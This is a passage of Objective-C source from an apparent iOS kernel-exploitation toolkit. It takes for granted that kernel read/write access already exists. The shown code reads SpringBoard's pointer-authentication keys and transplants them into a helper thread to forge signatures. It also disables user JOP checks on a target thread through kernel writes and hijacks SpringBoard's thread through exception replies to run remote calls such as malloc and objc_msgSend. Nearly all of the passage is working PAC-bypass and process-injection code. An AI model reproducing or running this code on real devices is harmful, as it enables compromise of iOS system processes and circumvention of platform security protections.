                  @"running signer JOP key readback") ||
        verifiedRop != ropKey || verifiedJop != jopKey) {
        if (error && !*error) *error = RCError(88,
            @"running signer key readback mismatch");
        goto cleanup;
    }
    RCLog(logger,
          @"RC DUO PAC_RUNNING keys_verified=1 helper=0x%016llx",
          helperThread);
    usleep(200000);
    atomic_store_explicit(&context->phase, 2, memory_order_release);
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&context->phase,
                                 memory_order_acquire) == 3) break;
        usleep(10000);
    }
    uint64_t result = atomic_load_explicit(&context->signedValue,
                                            memory_order_acquire);
    uint64_t local = RCLocalPACIA(UINT64_C(0x401),
                                   UINT64_C(0x7481000000000000));
    passed = atomic_load_explicit(&context->phase,
                                   memory_order_acquire) == 3 &&
             (result & kDuoUserVAMask) == UINT64_C(0x401) &&
             result != local;
    RCLog(logger,
          @"RC DUO PAC_RUNNING completed=%d different_from_local=%d signed=0x%016llx",
          atomic_load_explicit(&context->phase,
                               memory_order_acquire) == 3,
          result != local, result);
    if (!passed && error) *error = RCError(89,
        @"running signer did not produce a distinct target-key signature");
cleanup:
    if (MACH_PORT_VALID(helperMach)) {
        thread_terminate(helperMach);
        mach_port_deallocate(mach_task_self(), helperMach);
    }
    // The detached thread is no longer runnable after thread_terminate.
    free(context);
    return passed;
}

static void *RCDuoCooperativePACThread(void *rawContext) {
    RCDuoCoopPACContext *context = rawContext;
    atomic_store_explicit(&context->threadPort, mach_thread_self(),
                          memory_order_relaxed);
    atomic_store_explicit(&context->phase, 1, memory_order_release);
    for (;;) {
        while (atomic_load_explicit(&context->phase,
                                    memory_order_acquire) != 2)
            __asm__ volatile("yield");
        uint64_t first = atomic_load_explicit(&context->first,
                                               memory_order_relaxed);
        uint64_t firstModifier = atomic_load_explicit(
            &context->firstModifier, memory_order_relaxed);
        uint64_t second = atomic_load_explicit(&context->second,
                                                memory_order_relaxed);
        uint64_t secondModifier = atomic_load_explicit(
            &context->secondModifier, memory_order_relaxed);
        __asm__ volatile(
            "mov x16, %[first]\n"
            "mov x17, %[firstModifier]\n"
            ".long 0xdac10230\n"
            "mov %[first], x16\n"
            "mov x20, %[second]\n"
            "mov x21, %[secondModifier]\n"
            ".long 0xdac102b4\n"
            "mov %[second], x20\n"
            : [first] "+r"(first), [second] "+r"(second)
            : [firstModifier] "r"(firstModifier),
              [secondModifier] "r"(secondModifier)
            : "x16", "x17", "x20", "x21");
        atomic_store_explicit(&context->signedFirst, first,
                              memory_order_relaxed);
        atomic_store_explicit(&context->signedSecond, second,
                              memory_order_relaxed);
        if (context->computeJOPHashes) {
            context->originalJOPHash = RCComputeThreadStateJOPHash(
                &context->originalHashInputs);
            context->redirectedJOPHash = RCComputeThreadStateJOPHash(
                &context->redirectedHashInputs);
        }
        atomic_store_explicit(&context->phase, 3, memory_order_release);
        while (atomic_load_explicit(&context->phase,
                                    memory_order_acquire) == 3)
            __asm__ volatile("yield");
    }
}

static BOOL RCPrepareCooperativePACSigner(uint64_t selfTask,
                                          uint64_t ropKey, uint64_t jopKey,
                                          RCDuoPACSigner *signer,
                                          NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if ((ropKey | jopKey) == 0) {
        if (error) *error = RCError(56, @"target PAC keys were both zero");
        return NO;
    }
    signer->cooperative = calloc(1, sizeof(*signer->cooperative));
    if (!signer->cooperative) {
        if (error) *error = RCError(87,
            @"cooperative signer context allocation failed");
        return NO;
    }
    pthread_t pthread;
    int createResult = pthread_create(&pthread, NULL,
        RCDuoCooperativePACThread, signer->cooperative);
    if (createResult != 0) {
        if (error) *error = RCError(87,
            @"cooperative signer pthread_create failed");
        return NO;
    }
    pthread_detach(pthread);
    signer->cooperativeCreated = YES;
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&signer->cooperative->phase,
                                 memory_order_acquire) == 1) break;
        usleep(10000);
    }
    signer->thread = atomic_load_explicit(
        &signer->cooperative->threadPort, memory_order_acquire);
    if (!MACH_PORT_VALID(signer->thread)) {
        if (error) *error = RCError(87,
            @"cooperative signer thread did not publish its port");
        return NO;
    }
    if (!RCResolvePortKobject(selfTask, signer->thread,
                              &signer->kernelThread, error)) return NO;
    uint64_t originalRopKey = 0;
    uint64_t verifiedRopKey = 0, verifiedJopKey = 0;
    if (!RCRead64(signer->kernelThread + o->thread_rop_pid,
                  &originalRopKey, error,
                  @"cooperative signer original ROP key") ||
        !RCWrite64(signer->kernelThread + o->thread_rop_pid, ropKey,
                   error, @"cooperative signer ROP key") ||
        !RCWrite64(signer->kernelThread + o->thread_jop_pid, jopKey,
                   error, @"cooperative signer JOP key") ||
        !RCRead64(signer->kernelThread + o->thread_rop_pid,
                  &verifiedRopKey, error,
                  @"cooperative signer ROP key readback") ||
        !RCRead64(signer->kernelThread + o->thread_jop_pid,
                  &verifiedJopKey, error,
                  @"cooperative signer JOP key readback") ||
        verifiedRopKey != ropKey || verifiedJopKey != jopKey) {
        if (error && !*error) *error = RCError(57,
            @"cooperative signer key readback mismatch");
        return NO;
    }
    /* The PAC keys are loaded on context switch, not by the field stores.
     * Force one stop/resume after the verified transplant so the helper cannot
     * accidentally sign with whichever hardware key happened to be live. */
    kern_return_t switchKR = thread_suspend(signer->thread);
    if (switchKR != KERN_SUCCESS) {
        if (error) *error = RCError(159, [NSString stringWithFormat:
            @"cooperative signer forced switch suspend failed: 0x%x",
            switchKR]);
        return NO;
    }
    switchKR = thread_resume(signer->thread);
    if (switchKR != KERN_SUCCESS) {
        if (error) *error = RCError(159, [NSString stringWithFormat:
            @"cooperative signer forced switch resume failed: 0x%x",
            switchKR]);
        return NO;
    }
    signer->expectDifferent = originalRopKey != ropKey;
    return YES;
}

static BOOL RCExecuteCooperativePACSigner(RCDuoPACSigner *signer,
                                           uint64_t first,
                                           uint64_t firstModifier,
                                           uint64_t second,
                                           uint64_t secondModifier,
                                           uint64_t *signedFirst,
                                           uint64_t *signedSecond,
                                           NSError **error) {
    return RCExecuteCooperativePACSignerWithJOPHashes(
        signer, first, firstModifier, second, secondModifier,
        NULL, NULL, signedFirst, signedSecond, NULL, NULL, error);
}

static BOOL RCExecuteCooperativePACSignerWithJOPHashes(
    RCDuoPACSigner *signer,
    uint64_t first, uint64_t firstModifier,
    uint64_t second, uint64_t secondModifier,
    const RCDuoJOPHashInputs *originalHashInputs,
    const RCDuoJOPHashInputs *redirectedHashInputs,
    uint64_t *signedFirst, uint64_t *signedSecond,
    uint64_t *originalJOPHash, uint64_t *redirectedJOPHash,
    NSError **error) {
    RCDuoCoopPACContext *context = signer->cooperative;
    if (!context || !MACH_PORT_VALID(signer->thread) ||
        atomic_load_explicit(&context->phase, memory_order_acquire) != 1) {
        if (error) *error = RCError(34,
            @"cooperative PAC signer was not prepared");
        return NO;
    }
    BOOL computeJOPHashes = originalHashInputs && redirectedHashInputs &&
        originalJOPHash && redirectedJOPHash;
    if ((originalHashInputs || redirectedHashInputs || originalJOPHash ||
         redirectedJOPHash) && !computeJOPHashes) {
        if (error) *error = RCError(106,
            @"incomplete cooperative JOP hash request");
        return NO;
    }
    atomic_store_explicit(&context->first, first & kDuoUserVAMask,
                          memory_order_relaxed);
    atomic_store_explicit(&context->firstModifier, firstModifier,
                          memory_order_relaxed);
    atomic_store_explicit(&context->second, second & kDuoUserVAMask,
                          memory_order_relaxed);
    atomic_store_explicit(&context->secondModifier, secondModifier,
                          memory_order_relaxed);
    context->computeJOPHashes = computeJOPHashes;
    if (computeJOPHashes) {
        context->originalHashInputs = *originalHashInputs;
        context->redirectedHashInputs = *redirectedHashInputs;
        context->originalJOPHash = 0;
        context->redirectedJOPHash = 0;
    }
    atomic_store_explicit(&context->phase, 2, memory_order_release);
    for (unsigned tick = 0; tick < 1000; ++tick) {
        if (atomic_load_explicit(&context->phase,
                                 memory_order_acquire) == 3) break;
        usleep(10000);
    }
    if (atomic_load_explicit(&context->phase,
                             memory_order_acquire) != 3) {
        if (error) *error = RCError(58,
            @"cooperative PAC signer did not complete in ten seconds");
        return NO;
    }
    *signedFirst = atomic_load_explicit(&context->signedFirst,
                                        memory_order_acquire);
    *signedSecond = atomic_load_explicit(&context->signedSecond,
                                         memory_order_acquire);
    if (computeJOPHashes) {
        *originalJOPHash = context->originalJOPHash;
        *redirectedJOPHash = context->redirectedJOPHash;
    }
    uint64_t strippedFirst = first & kDuoUserVAMask;
    uint64_t strippedSecond = second & kDuoUserVAMask;
    uint64_t localSecond = RCLocalPACIA(strippedSecond, secondModifier);
    if ((*signedFirst & kDuoUserVAMask) != strippedFirst ||
        (*signedSecond & kDuoUserVAMask) != strippedSecond ||
        *signedFirst == strippedFirst || *signedSecond == strippedSecond ||
        (signer->expectDifferent && *signedSecond == localSecond)) {
        if (error) *error = RCError(58, [NSString stringWithFormat:
            @"cooperative PAC signature mismatch: first=0x%016llx second=0x%016llx local_second=0x%016llx target_key_diff=%d",
            *signedFirst, *signedSecond, localSecond,
            signer->expectDifferent]);
        return NO;
    }
    if (computeJOPHashes && (!*originalJOPHash || !*redirectedJOPHash)) {
        if (error) *error = RCError(107,
            @"cooperative JOP hash oracle returned zero");
        return NO;
    }
    atomic_store_explicit(&context->phase, 1, memory_order_release);
    return YES;
}

BOOL krw_duo_pac_signer_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(83,
            @"PAC signer probe requires exact Duo KRW");
        return NO;
    }
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    RCDuoPACSigner signer;
    RCInitializePACSigner(&signer);
    mach_port_t selfMach = MACH_PORT_NULL;
    uint64_t selfProc = 0, selfThread = 0;
    uint64_t keySourceProc = 0, keySourceThread = 0;
    uint64_t ropKey = 0, jopKey = 0;
    uint64_t signedPC = 0, signedLR = 0;
    BOOL passed = NO;
    BOOL targetKeys = [NSProcessInfo.processInfo.arguments
        containsObject:@"--rc-pac-signer-target-keys"];
    BOOL runningProbe = [NSProcessInfo.processInfo.arguments
        containsObject:@"--rc-pac-signer-running-thread"];
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    selfMach = mach_thread_self();
    if (!MACH_PORT_VALID(selfMach) ||
        !RCResolvePortKobject(selfProc + o->proc_task, selfMach,
                              &selfThread, &operationError) ||
        !RCRead64(selfThread + o->thread_rop_pid, &ropKey,
                  &operationError, @"own ROP key") ||
        !RCRead64(selfThread + o->thread_jop_pid, &jopKey,
                  &operationError, @"own JOP key") ||
        (ropKey | jopKey) == 0) goto cleanup;
    if (targetKeys) {
        pid_t targetPID = RCTargetPIDFromArguments();
        char targetName[17] = {0};
        if (targetPID < 0 ||
            !RCResolveProcByPID(targetPID, info.kernelSlide,
                                &keySourceProc, &operationError) ||
            !RCRead(keySourceProc + o->proc_name, targetName,
                    sizeof(targetName) - 1, &operationError,
                    @"signer key-source proc name") ||
            strcmp(targetName, "SpringBoard") != 0 ||
            !RCReadPointer(keySourceProc + o->proc_task + o->task_threads,
                           &keySourceThread, &operationError,
                           @"signer key-source first thread") ||
            !RCRead64(keySourceThread + o->thread_rop_pid, &ropKey,
                      &operationError, @"signer target ROP key") ||
            !RCRead64(keySourceThread + o->thread_jop_pid, &jopKey,
                      &operationError, @"signer target JOP key") ||
            (ropKey | jopKey) == 0) {
            if (!operationError) operationError = RCError(86,
                @"PAC signer target key source was not SpringBoard");
            goto cleanup;
        }
    }
    RCLog(logger,
        @"RC DUO PAC_SIGNER_PREFLIGHT prepared_keys=1 target_keys=%d thread=0x%016llx",
        targetKeys, selfThread);
    if (runningProbe) {
        passed = RCRunningPACProbe(selfProc + o->proc_task,
                                   ropKey, jopKey, logger,
                                   &operationError);
        goto cleanup;
    }
    if (!RCPreparePACSigner(selfProc + o->proc_task, ropKey, jopKey,
                            &signer, &operationError)) goto cleanup;
    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    if (!getpidSymbol) {
        operationError = RCError(84, @"PAC signer getpid symbol missing");
        goto cleanup;
    }
    passed = RCExecutePACSigner(
        &signer, (uint64_t)(uintptr_t)getpidSymbol,
        UINT64_C(0x7481000000000000), UINT64_C(0x401),
        UINT64_C(0x77d3000000000000), &signedPC, &signedLR,
        &operationError);
    RCLog(logger,
        @"RC DUO PAC_SIGNER_PREFLIGHT pass=%d pc=0x%016llx lr=0x%016llx",
        passed, signedPC, signedLR);

cleanup:
    if (signer.optionsMarked &&
        RCWrite64(signer.kernelThread + o->thread_options,
                  signer.originalOptions, NULL,
                  @"PAC signer probe options restore")) {
        signer.optionsMarked = NO;
    }
    BOOL quiesced = RCQuiesceTransport(
        180000, logger, &operationError, @"pac-signer-probe");
    if (quiesced && !signer.optionsMarked)
        RCDestroyPACSigner(&signer);
    else
        RCLog(logger,
            @"RC DUO PAC_SIGNER_PREFLIGHT quarantined=1 reboot_required=1");
    if (MACH_PORT_VALID(selfMach))
        mach_port_deallocate(mach_task_self(), selfMach);
    if ((!passed || !quiesced || signer.optionsMarked) && error)
        *error = operationError ?: RCError(85,
            @"PAC signer probe did not complete");
    return passed && quiesced && !signer.optionsMarked;
}

enum {
    RCDuoOverlaySpillBytes = 80,
    RCDuoOverlayTableMax = 0x140,
    RCDuoOverlayPhasePauseSeconds = 12,
};

static BOOL RCDuoTranslateSharedCacheAddress(
    RCDuoPACSigner *signer, uint64_t localAddress,
    BOOL requireImageSlide, uint64_t *targetAddress,
    NSError **error, NSString *label) {
    uint64_t canonical = localAddress & kDuoUserVAMask;
    uint32_t localSlide = signer->localSharedCacheSlide;
    uint32_t targetSlide = signer->targetSharedCacheSlide;
    if (!canonical || localSlide == UINT32_MAX ||
        targetSlide == UINT32_MAX ||
        (localSlide & 0x3fff) != 0 || (targetSlide & 0x3fff) != 0 ||
        canonical < localSlide) {
        if (error) *error = RCError(164, [NSString stringWithFormat:
            @"invalid shared-cache mapping for %@", label]);
        return NO;
    }
    if (requireImageSlide) {
        intptr_t imageSlide = 0;
        if (!RCDyldSlideForAddress(
                (const void *)(uintptr_t)canonical, &imageSlide) ||
            imageSlide < 0 || (uint64_t)imageSlide > UINT32_MAX ||
            (uint32_t)imageSlide != localSlide) {
            if (error) *error = RCError(164, [NSString stringWithFormat:
                @"%@ was not in the expected local shared cache", label]);
            return NO;
        }
    }
    uint64_t translated = canonical - localSlide + targetSlide;
    if (!translated || translated > kDuoUserVAMask) {
        if (error) *error = RCError(164, [NSString stringWithFormat:
            @"translated shared-cache address was invalid for %@", label]);
        return NO;
    }
    *targetAddress = translated;
    return YES;
}

static BOOL RCDuoRemoteDispatch(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t function, const uint64_t *arguments, NSUInteger argumentCount,
    const uint64_t *calleeSavedData, NSUInteger calleeSavedCount,
    uint64_t *result, krw_log_block_t logger, NSError **error,
    NSString *label) {
    if (!*pendingActive || !function || argumentCount > 8 ||
        calleeSavedCount > 10) {
        if (error) *error = RCError(160,
            [NSString stringWithFormat:@"invalid remote dispatch %@", label]);
        return NO;
    }

    uint64_t targetFunction = 0;
    if (!RCDuoTranslateSharedCacheAddress(
            signer, function, YES, &targetFunction, error, label)) {
        return NO;
    }
    RCDuoThreadState state = pending->state;
    uint64_t signedPC = 0, signedLR = 0;
    BOOL noPtrauth =
        (state.flags & RCArmThreadState64NoPtrauth) != 0;
    if (noPtrauth) {
        /* The exact x1 kernel's machine-thread flag makes the state converter
         * copy these canonical values without cross-task PAC authentication.
         * The callee's own PACIBSP/RETAB pair signs and authenticates the raw
         * 0x401 LR normally. */
        signedPC = targetFunction;
        signedLR = UINT64_C(0x401);
    } else {
        uint64_t pcModifier = RCBlendDiscriminator(
            state.flags, UINT64_C(0x7481000000000000));
        uint64_t lrModifier = RCBlendDiscriminator(
            state.flags, UINT64_C(0x77d3000000000000));
        if (!RCExecutePACSigner(signer, targetFunction, pcModifier,
                UINT64_C(0x401), lrModifier, &signedPC, &signedLR, error)) {
            return NO;
        }
    }
    state.flags &= ~(RCArmThreadState64IBSignedLR |
                     RCArmThreadState64KernelSignedPC |
                     RCArmThreadState64KernelSignedLR);
    state.pc = signedPC;
    state.lr = signedLR;
    memset(state.x, 0, 8 * sizeof(state.x[0]));
    for (NSUInteger index = 0; index < argumentCount; ++index)
        state.x[index] = arguments[index];
    for (NSUInteger index = 0; index < calleeSavedCount; ++index)
        state.x[19 + index] = calleeSavedData[index];

    if (!RCPrepareCrossProcessExceptionReply(
            targetThread, targetOriginalOptions, label, logger, error) ||
        !RCReplyException(pending, &state, error, label)) {
        return NO;
    }
    *pendingActive = NO;

    RCDuoExceptionMessage next = {0};
    if (!RCWaitException(exceptionPort, &next, 8000,
                         error, label)) return NO;
    *pending = next;
    *pendingActive = YES;
    BOOL valid = next.exception == EXC_BAD_ACCESS && next.codeCount >= 2 &&
        next.code[1] == UINT64_C(0x401);
    RCLog(logger,
        @"RC DUO CALL call=%@ mode=%@ function=0x%016llx return=0x%016llx exception=%u code1=0x%016llx valid=%d",
        label, noPtrauth ? @"no-ptrauth" : @"signed",
        targetFunction, next.state.x[0], next.exception,
        next.codeCount >= 2 ? next.code[1] : 0, valid);
    if (!valid) {
        if (error) *error = RCError(161, [NSString stringWithFormat:
            @"remote call %@ did not reach the return sentinel", label]);
        return NO;
    }
    if (result) *result = next.state.x[0];
    return YES;
}

static uint64_t RCDuoClass(RCDuoPACSigner *signer, const char *name) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        dlopen("/System/Library/Frameworks/Foundation.framework/Foundation",
               RTLD_NOW);
        dlopen("/System/Library/Frameworks/UIKit.framework/UIKit", RTLD_NOW);
        dlopen("/System/Library/Frameworks/QuartzCore.framework/QuartzCore",
               RTLD_NOW);
    });
    uint64_t target = 0;
    (void)RCDuoTranslateSharedCacheAddress(
        signer, (uint64_t)(uintptr_t)objc_getClass(name), NO,
        &target, NULL, [NSString stringWithFormat:@"class:%s", name]);
    return target;
}

static uint64_t RCDuoSelector(RCDuoPACSigner *signer, const char *name) {
    uint64_t target = 0;
    (void)RCDuoTranslateSharedCacheAddress(
        signer, (uint64_t)(uintptr_t)sel_registerName(name), NO,
        &target, NULL, [NSString stringWithFormat:@"selector:%s", name]);
    return target;
}

static BOOL RCDuoRemoteMessage(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t objcMsgSend, uint64_t receiver, const char *selector,
    NSUInteger argumentCount, uint64_t a1, uint64_t a2, uint64_t a3,
    uint64_t a4, uint64_t *result, krw_log_block_t logger,
    NSError **error) {
    uint64_t arguments[6] = {
        receiver, RCDuoSelector(signer, selector), a1, a2, a3, a4,
    };
    if (!arguments[1]) {
        if (error) *error = RCError(165, [NSString stringWithFormat:
            @"selector translation failed for %s", selector]);
        return NO;
    }
    return RCDuoRemoteDispatch(
        signer, targetThread, targetOriginalOptions, exceptionPort,
        pending, pendingActive, objcMsgSend, arguments, 2 + argumentCount,
        NULL, 0, result, logger, error,
        [NSString stringWithFormat:@"objc:%s", selector]);
}

static BOOL RCDuoRemotePhasePause(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t seconds, uint64_t difftimeFn, uint64_t runLoopFn,
    uint64_t runLoopMode,
    krw_log_block_t logger, NSError **error, NSString *phase) {
    /* On 24A446, entering a nested final commit loop after unhiding the
     * overlay can suspend SpringBoard past its watchdog deadline.  Reject
     * that phase before replying to the pending exception.  The overlay path
     * below commits through SpringBoard's restored outer run loop instead. */
    if (KRWDuoRemoteCallCurrentTarget() ==
            KRWDuoRemoteCallTarget24A446 &&
        [phase isEqualToString:@"phase-3-commit"]) {
        if (error) *error = RCError(170,
            @"24A446 final nested run loop is disabled");
        return NO;
    }
    /* Returning the target to its original main-loop state and then setting
     * AST_GUARD races a sleeping iPhone19,4 thread: machine.cpu_data is null
     * while it is off-CPU, so a raw AST store has no deterministic wakeup.
     * Run the target's main loop as a remote call instead. It services UI
     * work for the same 12-second check-in interval, then returns to our PACed
     * 0x401 sentinel and leaves a normal BAD_ACCESS pending for the next call.
     * difftime seeds d0 without requiring an ARM_NEON_STATE64 reply. */
    uint64_t arguments[2] = {seconds, 0};
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, difftimeFn, arguments, 2, NULL, 0,
            NULL, logger, error,
            [phase stringByAppendingString:@"-duration"])) {
        return NO;
    }
    arguments[0] = runLoopMode;
    arguments[1] = 0; /* returnAfterSourceHandled = false */
    uint64_t reason = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, runLoopFn, arguments, 2, NULL, 0,
            &reason, logger, error,
            [phase stringByAppendingString:@"-run-loop"])) {
        return NO;
    }
    RCLog(logger,
        @"RC DUO CALL phase=%@ resumed=1 method=remote-run-loop seconds=%u reason=%llu",
        phase, (unsigned)seconds, reason);
    return YES;
}

static BOOL RCDuoEnableNoPtrauthThreadState(
    uint64_t targetThread, uint64_t originalMachineFlagsWord,
    krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t desired = originalMachineFlagsWord |
        (uint64_t)RCArmMachineThreadDisableUserJOP;
    BOOL alreadyEnabled = desired == originalMachineFlagsWord;
    if (!alreadyEnabled &&
        !RCWrite64(targetThread + o->thread_machine_flags, desired, error,
                   @"target ARM_MACHINE_THREAD_DISABLE_USER_JOP")) {
        return NO;
    }
    uint64_t readback = 0;
    if (!RCRead64(targetThread + o->thread_machine_flags, &readback, error,
                  @"target machine flags readback") ||
        readback != desired) {
        if (error && !*error) *error = RCError(168,
            [NSString stringWithFormat:
                @"target no-ptrauth flag readback mismatch: got=0x%016llx expected=0x%016llx",
                readback, desired]);
        return NO;
    }
    RCLog(logger,
        @"RC DUO STATE_MODE no_ptrauth=1 already=%d machine_word=0x%016llx persistent=target-lifetime",
        alreadyEnabled, readback);
    return YES;
}

static BOOL RCDuoRunOverlay(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    void (^progress)(NSInteger), krw_log_block_t logger, NSError **error) {
    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                         "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t memsetFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn)
        setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                         "difftime");
    uint64_t atofFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "atof");
    uint64_t runLoopFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "CFRunLoopRunInMode");
    void *runLoopModeSymbol = dlsym(
        RTLD_DEFAULT, "kCFRunLoopDefaultMode");
    uint64_t runLoopMode = runLoopModeSymbol ?
        *(uint64_t *)runLoopModeSymbol : 0;
    if (!objcMsgSend || !mallocFn || !memsetFn || !setjmpFn ||
        !difftimeFn || !atofFn || !runLoopFn || !runLoopMode) {
        if (error) *error = RCError(164,
            @"shared-cache call targets were unavailable");
        return NO;
    }
    if (!RCDuoTranslateSharedCacheAddress(
            signer, runLoopMode, NO, &runLoopMode, error,
            @"kCFRunLoopDefaultMode")) return NO;

    uint64_t appClass = RCDuoClass(signer, "UIApplication");
    uint64_t windowClass = RCDuoClass(signer, "UIWindow");
    uint64_t imageClass = RCDuoClass(signer, "UIImage");
    uint64_t imageViewClass = RCDuoClass(signer, "UIImageView");
    uint64_t configurationClass = RCDuoClass(
        signer, "UIImageSymbolConfiguration");
    uint64_t stringClass = RCDuoClass(signer, "NSString");
    uint64_t numberClass = RCDuoClass(signer, "NSNumber");
    uint64_t animationClass = RCDuoClass(signer, "CABasicAnimation");
    uint64_t timingClass = RCDuoClass(signer, "CAMediaTimingFunction");
    if (!appClass || !windowClass || !imageClass || !imageViewClass ||
        !stringClass || !numberClass || !animationClass) {
        if (error) *error = RCError(165, @"UIKit class resolution failed");
        return NO;
    }

    void *linearSymbol = dlsym(RTLD_DEFAULT,
                               "kCAMediaTimingFunctionLinear");
    uint64_t linearName = linearSymbol ? *(uint64_t *)linearSymbol : 0;
    if (linearName && !RCDuoTranslateSharedCacheAddress(
            signer, linearName, NO, &linearName, error,
            @"kCAMediaTimingFunctionLinear")) return NO;
    NSString *imagePath = [NSBundle.mainBundle
        pathForResource:@"revealer_squircle" ofType:@"png"];
    if (!imagePath.length) {
        if (error) *error = RCError(166, @"overlay image is missing");
        return NO;
    }

    char table[RCDuoOverlayTableMax] = {0};
    size_t length = 0;
    const char *path = imagePath.fileSystemRepresentation;
    size_t pathLength = strlen(path) + 1;
    if (pathLength >= sizeof(table)) return NO;
    memcpy(table, path, pathLength);
    length = pathLength;
#define RC_DUO_APPEND_TEXT(variable, text) \
    size_t variable = length; \
    memcpy(table + length, text, sizeof(text)); \
    length += sizeof(text)
    RC_DUO_APPEND_TEXT(offsetKeyX, "position.x");
    RC_DUO_APPEND_TEXT(offsetKeyY, "position.y");
    RC_DUO_APPEND_TEXT(offsetKeyBX, "x");
    RC_DUO_APPEND_TEXT(offsetKeyBY, "y");
    RC_DUO_APPEND_TEXT(offsetDurationX, "2.4");
    RC_DUO_APPEND_TEXT(offsetDurationY, "3.2");
    RC_DUO_APPEND_TEXT(offsetStar, "star.fill");
#undef RC_DUO_APPEND_TEXT
    if (length > sizeof(table)) return NO;

    uint64_t result = 0;
    uint64_t arguments[8] = {0};
    if (progress) progress(1);
    arguments[0] = 0x400;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, mallocFn, arguments, 1,
            NULL, 0, &result, logger, error, @"malloc")) return NO;
    uint64_t buffer = result;
    if (!buffer) return NO;
    arguments[0] = buffer;
    arguments[1] = 0;
    arguments[2] = 0x400;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, memsetFn, arguments, 3,
            NULL, 0, NULL, logger, error, @"memset")) return NO;
    NSUInteger spills = (length + RCDuoOverlaySpillBytes - 1) /
        RCDuoOverlaySpillBytes;
    for (NSUInteger spill = 0; spill < spills; ++spill) {
        uint64_t data[10] = {0};
        size_t amount = length - spill * RCDuoOverlaySpillBytes;
        if (amount > RCDuoOverlaySpillBytes)
            amount = RCDuoOverlaySpillBytes;
        memcpy(data, table + spill * RCDuoOverlaySpillBytes, amount);
        arguments[0] = buffer + spill * RCDuoOverlaySpillBytes;
        if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
                exceptionPort, pending, pendingActive, setjmpFn, arguments, 1,
                data, 10, NULL, logger, error, @"setjmp-spill")) return NO;
    }

    uint64_t app = 0, windows = 0, host = 0, scene = 0, window = 0;
    if (!RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, appClass,
            "sharedApplication", 0, 0, 0, 0, 0, &app, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, app,
            "windows", 0, 0, 0, 0, 0, &windows, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, windows,
            "firstObject", 0, 0, 0, 0, 0, &host, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, host,
            "windowScene", 0, 0, 0, 0, 0, &scene, logger, error) || !scene ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, windowClass,
            "alloc", 0, 0, 0, 0, 0, &window, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "initWithWindowScene:", 1, scene, 0, 0, 0, &window, logger,
            error) || !window) return NO;
    arguments[0] = 1000000;
    arguments[1] = 0;
    if (!RCDuoRemoteDispatch(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, difftimeFn, arguments, 2,
            NULL, 0, NULL, logger, error, @"window-level") ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "setWindowLevel:", 0, 0, 0, 0, 0, NULL, logger, error) ||
        !RCDuoRemoteMessage(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive, objcMsgSend, window,
            "setUserInteractionEnabled:", 1, 0, 0, 0, 0, NULL, logger,
            error)) return NO;

    if (!RCDuoRemotePhasePause(signer, targetThread, targetOriginalOptions,
            exceptionPort, pending, pendingActive,
            RCDuoOverlayPhasePauseSeconds, difftimeFn, runLoopFn,
            runLoopMode, logger, error, @"phase-1")) return NO;
    if (progress) progress(2);

